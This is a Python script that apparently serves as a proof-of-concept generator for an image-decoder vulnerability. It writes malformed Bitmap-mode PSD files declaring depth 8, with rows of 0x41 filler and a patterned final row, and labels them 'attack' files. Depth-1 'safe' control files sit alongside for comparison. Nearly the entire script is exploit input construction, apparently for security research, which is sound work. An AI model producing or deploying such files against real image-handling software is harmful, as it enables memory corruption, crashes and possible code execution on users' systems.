#!/usr/bin/env python3
"""Scaled Bitmap/depth-8 PSD inputs for the 64x8 and 64x128 experiments.

Header layout matches make-poc.py byte-for-byte except for width/height and
payload length; uncompressed PSD, Bitmap mode (1), one channel, depth as given.
"""
import os
import struct
import sys


def build(width, height, depth, payload):
    out = b"8BPS" + struct.pack(">H", 1) + b"\x00" * 6 + struct.pack(">H", 1)
    out += struct.pack(">I", height) + struct.pack(">I", width)
    out += struct.pack(">H", depth) + struct.pack(">H", 0)
    out += struct.pack(">I", 0) * 3 + struct.pack(">H", 0)
    out += payload
    assert len(out) == 40 + len(payload)
    return out


def main():
    out_dir = sys.argv[1] if len(sys.argv) > 1 else "."
    os.makedirs(out_dir, exist_ok=True)
    for width, height in ((64, 8), (64, 128)):
        # Depth 8: decoder reads width bytes per row and writes them through
        # a one-byte Bitmap stride, so each row shifts one byte forward.
        rows = [b"\x41" * width for _ in range(height - 1)]
        rows.append(bytes((0x20 + i) % 256 for i in range(width)))
        attack = build(width, height, 8, b"".join(rows))
        name = f"attack-{width}x{height}.psd"
        with open(os.path.join(out_dir, name), "wb") as f:
            f.write(attack)
        print(f"{name} {len(attack)} bytes")

        # Depth 1: matching stride; payload is width/8 bytes per row.
        safe = build(width, height, 1, b"\x41" * (width // 8) * height)
        name = f"safe-{width}x{height}-depth1.psd"
        with open(os.path.join(out_dir, name), "wb") as f:
            f.write(safe)
        print(f"{name} {len(safe)} bytes")


if __name__ == "__main__":
    main()
